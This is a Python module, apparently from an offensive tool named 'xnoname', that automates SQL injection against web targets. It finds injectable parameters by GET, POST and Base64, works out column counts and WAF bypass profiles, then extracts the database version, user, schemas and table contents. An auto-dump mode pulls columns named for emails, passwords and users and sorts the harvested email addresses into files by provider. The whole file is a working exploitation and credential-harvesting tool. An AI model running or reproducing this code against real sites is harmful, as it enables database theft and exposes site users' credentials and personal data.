"""OOP SQL Injection scanning and extraction modules (Union, Error, POST, Base64)."""

import base64
import difflib
import re
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import parse_qsl, urlencode, urljoin, urlparse, urlunparse

from xnoname.core.base import BaseModule, Finding, ScanResult, Severity
from xnoname.core.payloads import MARKER_HEX, MARKER_TEXT, PayloadRegistry, TamperProfile
from xnoname.core.smart import normalize_url


class ParameterSplitter:
    """Splits multi-parameter URLs so each parameter can be tested independently."""

    @staticmethod
    def split_get_params(url: str) -> List[str]:
        parsed = urlparse(url)
        pairs = parse_qsl(parsed.query, keep_blank_values=True)
        if len(pairs) <= 1:
            return [url]

        targets: List[str] = []
        for idx in range(len(pairs)):
            reordered = [p for i, p in enumerate(pairs) if i != idx] + [pairs[idx]]
            new_query = urlencode(reordered)
            targets.append(urlunparse(parsed._replace(query=new_query)))
        return targets


class UnionSQLiScanner:
    """Reusable Union-based SQLi scanner with WAF tamper fallback."""

    def __init__(self, module: "SQLiModule") -> None:
        self.m = module

    def _send(
        self,
        url: str,
        suffix: str,
        method: str = "GET",
        post_data: Optional[Dict[str, str]] = None,
        post_param: Optional[str] = None,
        encode_b64: bool = False,
    ):
        if method.upper() == "POST" and post_data is not None and post_param:
            payload_data = dict(post_data)
            val = payload_data.get(post_param, "") + suffix
            if encode_b64:
                val = base64.b64encode(val.encode()).decode()
            payload_data[post_param] = val
            return self.m.http.post(url, data=payload_data)

        if encode_b64 and "=" in url:
            prefix, raw_val = url.rsplit("=", 1)
            encoded = base64.b64encode((raw_val + suffix).encode()).decode()
            return self.m.http.get(f"{prefix}={encoded}")

        return self.m.http.get(f"{url}{suffix}")

    def check_vulnerability(
        self,
        url: str,
        method: str = "GET",
        post_data: Optional[Dict[str, str]] = None,
        post_param: Optional[str] = None,
        encode_b64: bool = False,
    ) -> Tuple[bool, Optional[str]]:
        base_resp = self._send(url, "", method, post_data, post_param, encode_b64)
        if base_resp.error:
            return False, f"Connection error: {base_resp.error}"

        quote_resp = self._send(url, "'", method, post_data, post_param, encode_b64)
        err = PayloadRegistry.detect_sql_error(quote_resp.text)
        if err:
            return True, f"SQL error signature matched: {err}"

        ratio = difflib.SequenceMatcher(None, base_resp.text, quote_resp.text).ratio()
        if ratio < 0.95:
            return True, f"Response diff anomaly (similarity={ratio:.2f})"

        return False, None

    def detect_quote_prefix(
        self,
        url: str,
        method: str = "GET",
        post_data: Optional[Dict[str, str]] = None,
        post_param: Optional[str] = None,
        encode_b64: bool = False,
    ) -> str:
        base_resp = self._send(url, "", method, post_data, post_param, encode_b64)
        if base_resp.error:
            return ""
        quote_resp = self._send(url, "'", method, post_data, post_param, encode_b64)
        comment_resp = self._send(url, "'--+", method, post_data, post_param, encode_b64)
        if quote_resp.error or comment_resp.error:
            return ""
        comment_sim = difflib.SequenceMatcher(None, base_resp.text, comment_resp.text).ratio()
        quote_sim = difflib.SequenceMatcher(None, base_resp.text, quote_resp.text).ratio()
        if comment_sim >= 0.95 and (
            PayloadRegistry.detect_sql_error(quote_resp.text) or quote_sim < 0.95
        ):
            return "'"
        return ""

    def find_column_count(
        self,
        url: str,
        method: str = "GET",
        post_data: Optional[Dict[str, str]] = None,
        post_param: Optional[str] = None,
        encode_b64: bool = False,
        quote_prefix: str = "",
    ) -> Optional[int]:
        for order_prefix in PayloadRegistry.ORDER_BY_PREFIXES:
            base_resp = self._send(url, f"{quote_prefix}{order_prefix}1--+", method, post_data, post_param, encode_b64)
            if base_resp.error or base_resp.status_code in (403, 406) or PayloadRegistry.detect_sql_error(base_resp.text):
                continue

            for col in range(self.m.config.order_start, self.m.config.max_columns + 1):
                resp = self._send(url, f"{quote_prefix}{order_prefix}{col}--+", method, post_data, post_param, encode_b64)
                if PayloadRegistry.detect_sql_error(resp.text) or (
                    difflib.SequenceMatcher(None, base_resp.text, resp.text).ratio() < 0.85
                ):
                    return col - 1 if col > 1 else None
            return None
        return None

    def find_injectable_columns(
        self,
        url: str,
        col_count: int,
        method: str = "GET",
        post_data: Optional[Dict[str, str]] = None,
        post_param: Optional[str] = None,
        encode_b64: bool = False,
        quote_prefix: str = "",
    ) -> Tuple[Optional[TamperProfile], List[int]]:
        marker_sets = [
            [f"0x{(MARKER_TEXT + str(i)).encode().hex()}" for i in range(1, col_count + 1)],
            [f"concat({MARKER_HEX},{i})" for i in range(1, col_count + 1)],
            [f"'{MARKER_TEXT}{i}'" for i in range(1, col_count + 1)],
        ]
        profiles = PayloadRegistry.get_tamper_profiles()

        for cols in marker_sets:
            col_expr = ",".join(cols)
            for profile in profiles:
                suffix = f"{quote_prefix}{profile.union_prefix}{col_expr}--+"
                resp = self._send(url, suffix, method, post_data, post_param, encode_b64)
                if resp.error:
                    continue
                matches = re.findall(rf"{MARKER_TEXT}(\d+)", resp.text)
                if matches:
                    return profile, sorted({int(m) for m in matches})

        # Fallback: probe one column at a time with NULLs to avoid strict type-mismatch errors (e.g. MSSQL/PostgreSQL)
        for profile in profiles[:2]:
            found: List[int] = []
            for idx in range(1, col_count + 1):
                cols = [f"'{MARKER_TEXT}{idx}'" if i == idx else "NULL" for i in range(1, col_count + 1)]
                suffix = f"{quote_prefix}{profile.union_prefix}{','.join(cols)}--+"
                resp = self._send(url, suffix, method, post_data, post_param, encode_b64)
                if not resp.error and f"{MARKER_TEXT}{idx}" in resp.text:
                    found.append(idx)
            if found:
                return profile, found
        return None, []

    def _inject_union_expr(
        self,
        url: str,
        col_count: int,
        inject_col: int,
        profile: TamperProfile,
        expr: str,
        method: str = "GET",
        post_data: Optional[Dict[str, str]] = None,
        post_param: Optional[str] = None,
        encode_b64: bool = False,
        quote_prefix: str = "",
        filler: str = "1",
    ) -> str:
        cols = [expr if i == inject_col else (str(i) if filler == "i" else filler) for i in range(1, col_count + 1)]
        suffix = f"{quote_prefix}{profile.union_prefix}{','.join(cols)}--+"
        resp = self._send(url, suffix, method, post_data, post_param, encode_b64)
        return "" if resp.error else resp.text

    def extract_db_info(
        self,
        url: str,
        col_count: int,
        inject_col: int,
        profile: TamperProfile,
        method: str = "GET",
        post_data: Optional[Dict[str, str]] = None,
        post_param: Optional[str] = None,
        encode_b64: bool = False,
        quote_prefix: str = "",
    ) -> Dict[str, str]:
        exprs = [
            "concat(0x3c6c693e,version(),0x3a3a,database(),0x3a3a,user(),0x3c2f6c693e)",
            "CHAR(60)+CHAR(108)+CHAR(105)+CHAR(62)+CAST(@@version AS varchar(200))+CHAR(58)+CHAR(58)+CAST(db_name() AS varchar(120))+CHAR(58)+CHAR(58)+CAST(system_user AS varchar(120))+CHAR(60)+CHAR(47)+CHAR(108)+CHAR(105)+CHAR(62)",
        ]
        for expr in exprs:
            for filler in ("i", "NULL"):
                body = self._inject_union_expr(
                    url, col_count, inject_col, profile, expr,
                    method, post_data, post_param, encode_b64, quote_prefix, filler=filler,
                )
                if not body:
                    continue
                m = re.search(r"<li>([^<]+::[^<]+::[^<]+)</li>", body, re.IGNORECASE)
                if m:
                    ver, db, usr = m.group(1).split("::", 2)
                    return {"version": ver.strip(), "database": db.strip(), "user": usr.strip()}
        return {}

    def extract_databases(
        self,
        url: str,
        col_count: int,
        inject_col: int,
        profile: TamperProfile,
        method: str = "GET",
        post_data: Optional[Dict[str, str]] = None,
        post_param: Optional[str] = None,
        encode_b64: bool = False,
        quote_prefix: str = "",
    ) -> List[str]:
        for query in PayloadRegistry.SCHEMA_QUERIES:
            body = self._inject_union_expr(
                url, col_count, inject_col, profile, query,
                method, post_data, post_param, encode_b64, quote_prefix, filler="i",
            )
            if not body:
                continue
            normalized = body.replace("&lt;li&gt;", "<li>")
            items = re.findall(r"<li>([^<,]+)", normalized, re.IGNORECASE)
            cleaned = [item.strip() for item in items if item.strip()]
            if cleaned:
                return list(dict.fromkeys(cleaned))
        return []

    def extract_dios(
        self,
        url: str,
        col_count: int,
        inject_col: int,
        profile: TamperProfile,
        method: str = "GET",
        post_data: Optional[Dict[str, str]] = None,
        post_param: Optional[str] = None,
        encode_b64: bool = False,
        quote_prefix: str = "",
    ) -> List[str]:
        for template in PayloadRegistry.DIOS_TEMPLATES:
            body = self._inject_union_expr(
                url, col_count, inject_col, profile, template,
                method, post_data, post_param, encode_b64, quote_prefix, filler="i",
            )
            if not body:
                continue
            normalized = body.replace("&lt;li&gt;", "<li>")
            items = re.findall(r"<li>([^<]+::[^<]+)", normalized, re.IGNORECASE)
            if items:
                return list(dict.fromkeys(item.strip() for item in items if item.strip()))
        return []

    def dump_table_columns(
        self,
        url: str,
        col_count: int,
        inject_col: int,
        profile: TamperProfile,
        table: str,
        columns: List[str],
        method: str = "GET",
        post_data: Optional[Dict[str, str]] = None,
        post_param: Optional[str] = None,
        encode_b64: bool = False,
        quote_prefix: str = "",
    ) -> List[str]:
        """Dump rows for specific columns from a table using UNION SELECT."""
        col_expr = ",0x3a,".join(columns)
        for template in PayloadRegistry.DUMP_TEMPLATES:
            expr = template.format(table=table, columns=col_expr)
            body = self._inject_union_expr(
                url, col_count, inject_col, profile, expr,
                method, post_data, post_param, encode_b64, quote_prefix, filler="i",
            )
            if not body:
                continue
            normalized = body.replace("&lt;li&gt;", "<li>")
            rows = re.findall(r"<li>([^<]+)", normalized, re.IGNORECASE)
            if rows:
                return list(dict.fromkeys(r.strip() for r in rows if r.strip()))
        return []


class ErrorSQLiScanner:
    """Reusable Error-Based SQLi scanner (extractvalue / updatexml / rand / MSSQL convert)."""

    def __init__(self, module: "SQLiModule") -> None:
        self.m = module

    def _probe_expr(self, url: str, expr: str, templates: Optional[List[str]] = None) -> Tuple[Optional[str], Optional[str]]:
        for tmpl in (templates or list(PayloadRegistry.ERROR_BASED_PAYLOADS)):
            payload = tmpl.format(expr=expr)
            resp = self.m.http.get(f"{url}{payload}")
            if resp.error:
                continue
            match = re.search(r"~([^~]{1,200})~", resp.text)
            if match:
                return match.group(1).strip(), tmpl
        return None, None

    def scan(self, url: str) -> List[Finding]:
        findings: List[Finding] = []
        dialects = [
            (
                "mysql",
                {
                    "version": "version()",
                    "database": "database()",
                    "user": "user()",
                    "databases": "SELECT GROUP_CONCAT(schema_name) FROM information_schema.schemata",
                    "tables": "SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()",
                },
            ),
            (
                "mssql",
                {
                    "version": "@@version",
                    "database": "db_name()",
                    "user": "system_user",
                    "databases": "SELECT TOP 1 name FROM master..sysdatabases WHERE dbid>4",
                    "tables": "SELECT TOP 1 table_name FROM information_schema.tables",
                },
            ),
        ]

        working_tmpl: Optional[str] = None
        for _, expr_map in dialects:
            templates = [working_tmpl] if working_tmpl else None
            val, tmpl = self._probe_expr(url, expr_map["version"], templates)
            if not val or not tmpl:
                continue
            working_tmpl = tmpl
            findings.append(
                Finding(
                    category="sqli_error_based",
                    target=url,
                    detail=f"version: {val}",
                    severity=Severity.HIGH,
                    payload=tmpl.format(expr=expr_map["version"]),
                )
            )
            for label in ("database", "user", "databases", "tables"):
                extra_val, _ = self._probe_expr(url, expr_map[label], [working_tmpl])
                if extra_val:
                    findings.append(
                        Finding(
                            category="sqli_error_based",
                            target=url,
                            detail=f"{label}: {extra_val}",
                            severity=Severity.HIGH,
                            payload=working_tmpl.format(expr=expr_map[label]),
                        )
                    )
            break
        return findings


class SQLiModule(BaseModule):
    """Unified SQL Injection module supporting GET, POST, Base64, Union, and Error modes."""

    name = "sqli"
    description = "Union & Error-based SQLi auditing (GET/POST/Base64/Batch)"

    def __init__(self, config, http_client, reporter, ui) -> None:
        super().__init__(config, http_client, reporter, ui)
        self.union_scanner = UnionSQLiScanner(self)
        self.error_scanner = ErrorSQLiScanner(self)

    def _save_email_buckets(self, rows: List[str], host: str) -> None:
        buckets: Dict[str, List[str]] = {}
        for row in rows:
            if "@" not in row:
                continue
            lower = row.lower()
            if "@gmail." in lower:
                buckets.setdefault("emails_gmail.txt", []).append(row)
            elif "@yahoo." in lower:
                buckets.setdefault("emails_yahoo.txt", []).append(row)
            elif "@hotmail." in lower or "@outlook." in lower or "@live." in lower:
                buckets.setdefault("emails_hotmail.txt", []).append(row)
            elif "@aol." in lower:
                buckets.setdefault("emails_aol.txt", []).append(row)
            else:
                buckets.setdefault("emails_other.txt", []).append(row)
        for fname, items in buckets.items():
            self.reporter.save_lines(fname, items, host=host)

    def _discover_param_urls(self, base_url: str, max_links: int = 20) -> List[str]:
        """Auto-discover parameterized links when a base URL without query params is provided."""
        resp = self.http.get(base_url)
        if resp.error or not resp.text:
            return []
        base_host = urlparse(base_url).netloc
        found: List[str] = []
        seen = set()
        for raw_href in re.findall(r'href=["\']([^"\'#]+)["\']', resp.text, re.IGNORECASE):
            full = urljoin(base_url, raw_href.strip())
            parsed = urlparse(full)
            if parsed.scheme in ("http", "https") and parsed.netloc == base_host and parsed.query and full not in seen:
                seen.add(full)
                found.append(full)
                if len(found) >= max_links:
                    break
        return found

    def run(
        self,
        target: str = "",
        targets: Optional[List[str]] = None,
        mode: str = "union",
        method: str = "GET",
        post_data: Optional[Dict[str, str]] = None,
        post_param: Optional[str] = None,
        encode_b64: bool = False,
        dump_table: Optional[str] = None,
        dump_columns: Optional[List[str]] = None,
        auto_dump: bool = False,
        **kwargs: Any,
    ) -> ScanResult:
        raw_list = [item.strip() for item in (targets if targets else ([target] if target.strip() else [])) if item.strip()]
        target_list = [normalize_url(item) for item in raw_list]
        agg_result = ScanResult(
            module_name=f"sqli_{mode}",
            target=(target_list[0] if target_list else target.strip()) or "none",
        )
        if not target_list:
            agg_result.errors.append("Target URL or URL list file is required.")
            self.reporter.save_scan_result(agg_result)
            return agg_result

        for raw_orig, raw_url in zip(raw_list, target_list):
            if method.upper() == "GET" and not encode_b64 and "?" not in raw_url:
                self.ui.info(f"No query parameters in {raw_url}; auto-crawling for parameterized links...")
                discovered = self._discover_param_urls(raw_url)
                if not discovered and not raw_orig.startswith(("http://", "https://")):
                    https_url = normalize_url(raw_orig, default_scheme="https")
                    discovered = self._discover_param_urls(https_url)
                    if discovered:
                        raw_url = https_url
                if not discovered:
                    agg_result.errors.append(f"{raw_url}: No parameterized links found to test.")
                    continue
                expanded: List[str] = []
                for link in discovered:
                    expanded.extend(ParameterSplitter.split_get_params(link))
            else:
                expanded = (
                    ParameterSplitter.split_get_params(raw_url)
                    if method.upper() == "GET" and not encode_b64
                    else [raw_url]
                )
            for url in expanded:
                self.ui.info(f"Testing [{mode.upper()}] {url}")
                if mode == "error":
                    findings = self.error_scanner.scan(url)
                    for f in findings:
                        agg_result.add_finding(f)
                    continue

                is_vuln, reason = self.union_scanner.check_vulnerability(
                    url, method, post_data, post_param, encode_b64
                )
                if not is_vuln:
                    if reason:
                        agg_result.errors.append(f"{url}: {reason}")
                    if mode == "auto" and method.upper() == "GET" and not encode_b64:
                        for f in self.error_scanner.scan(url):
                            agg_result.add_finding(f)
                    continue

                agg_result.add_finding(
                    Finding(
                        category="sqli_candidate",
                        target=url,
                        detail=reason or "SQLi behavior detected",
                        severity=Severity.MEDIUM,
                    )
                )

                quote_prefix = self.union_scanner.detect_quote_prefix(
                    url, method, post_data, post_param, encode_b64
                )
                cols = self.union_scanner.find_column_count(
                    url, method, post_data, post_param, encode_b64, quote_prefix=quote_prefix
                )
                if not cols and quote_prefix == "":
                    cols = self.union_scanner.find_column_count(
                        url, method, post_data, post_param, encode_b64, quote_prefix="'"
                    )
                    if cols:
                        quote_prefix = "'"

                if not cols:
                    self.ui.warning(f"Could not determine column count for {url}")
                    if mode in ("auto", "union") and method.upper() == "GET" and not encode_b64:
                        for f in self.error_scanner.scan(url):
                            agg_result.add_finding(f)
                    continue

                profile, inj_cols = self.union_scanner.find_injectable_columns(
                    url, cols, method, post_data, post_param, encode_b64, quote_prefix=quote_prefix
                )
                if not profile or not inj_cols:
                    self.ui.warning(f"Columns={cols}, but no reflected UNION column found.")
                    if mode in ("auto", "union") and method.upper() == "GET" and not encode_b64:
                        for f in self.error_scanner.scan(url):
                            agg_result.add_finding(f)
                    continue

                agg_result.add_finding(
                    Finding(
                        category="sqli_union",
                        target=url,
                        detail=f"Columns={cols}, Injectable={inj_cols}, Tamper={profile.name}, Quote={quote_prefix or 'none'}",
                        severity=Severity.HIGH,
                        payload=f"{quote_prefix}{profile.union_prefix}",
                    )
                )

                host = self.reporter.extract_host(url)
                db_info = self.union_scanner.extract_db_info(
                    url, cols, inj_cols[0], profile, method, post_data, post_param, encode_b64, quote_prefix=quote_prefix
                )
                if db_info:
                    agg_result.add_finding(
                        Finding(
                            category="sqli_db_info",
                            target=url,
                            detail=f"DB={db_info['database']} | User={db_info['user']} | Version={db_info['version']}",
                            severity=Severity.HIGH,
                        )
                    )

                databases = self.union_scanner.extract_databases(
                    url, cols, inj_cols[0], profile, method, post_data, post_param, encode_b64, quote_prefix=quote_prefix
                )
                if databases:
                    self.reporter.save_lines("databases.txt", databases, host=host)
                    agg_result.add_finding(
                        Finding(
                            category="sqli_databases",
                            target=url,
                            detail=f"Databases ({len(databases)}): {', '.join(databases[:10])}",
                            severity=Severity.HIGH,
                        )
                    )

                dios_items = self.union_scanner.extract_dios(
                    url, cols, inj_cols[0], profile, method, post_data, post_param, encode_b64, quote_prefix=quote_prefix
                )
                if dios_items:
                    self.reporter.save_lines("schema_dump.txt", dios_items, host=host)
                    agg_result.add_finding(
                        Finding(
                            category="sqli_schema_dump",
                            target=url,
                            detail=f"Extracted {len(dios_items)} table::column entries",
                            severity=Severity.CRITICAL,
                        )
                    )
                    if auto_dump:
                        grouped: Dict[str, List[str]] = {}
                        for entry in dios_items:
                            if "::" not in entry:
                                continue
                            tbl, col = entry.split("::", 1)
                            if re.search(r"(email|mail|pass|pssw|pwd|user)", col, re.IGNORECASE):
                                grouped.setdefault(tbl, []).append(col)
                        for tbl, tbl_cols in grouped.items():
                            rows = self.union_scanner.dump_table_columns(
                                url, cols, inj_cols[0], profile, tbl, tbl_cols[:4],
                                method, post_data, post_param, encode_b64, quote_prefix=quote_prefix,
                            )
                            if rows:
                                safe_tbl = self.reporter._safe_filename(tbl, fallback="table")
                                self.reporter.save_lines(f"dump_{safe_tbl}.txt", rows, host=host)
                                self._save_email_buckets(rows, host)
                                agg_result.add_finding(
                                    Finding(
                                        category="sqli_data_dump",
                                        target=url,
                                        detail=f"Auto-dumped {len(rows)} row(s) from {tbl} ({','.join(tbl_cols[:4])})",
                                        severity=Severity.CRITICAL,
                                    )
                                )

                if dump_table and dump_columns:
                    rows = self.union_scanner.dump_table_columns(
                        url, cols, inj_cols[0], profile, dump_table, dump_columns,
                        method, post_data, post_param, encode_b64, quote_prefix=quote_prefix,
                    )
                    if rows:
                        host = self.reporter.extract_host(url)
                        safe_tbl = self.reporter._safe_filename(dump_table, fallback="table")
                        self.reporter.save_lines(f"dump_{safe_tbl}.txt", rows, host=host)
                        self._save_email_buckets(rows, host)
                        agg_result.add_finding(
                            Finding(
                                category="sqli_data_dump",
                                target=url,
                                detail=f"Dumped {len(rows)} row(s) from {dump_table}",
                                severity=Severity.CRITICAL,
                            )
                        )

        if target_list:
            self.reporter.save_scan_result(agg_result)
        return agg_result
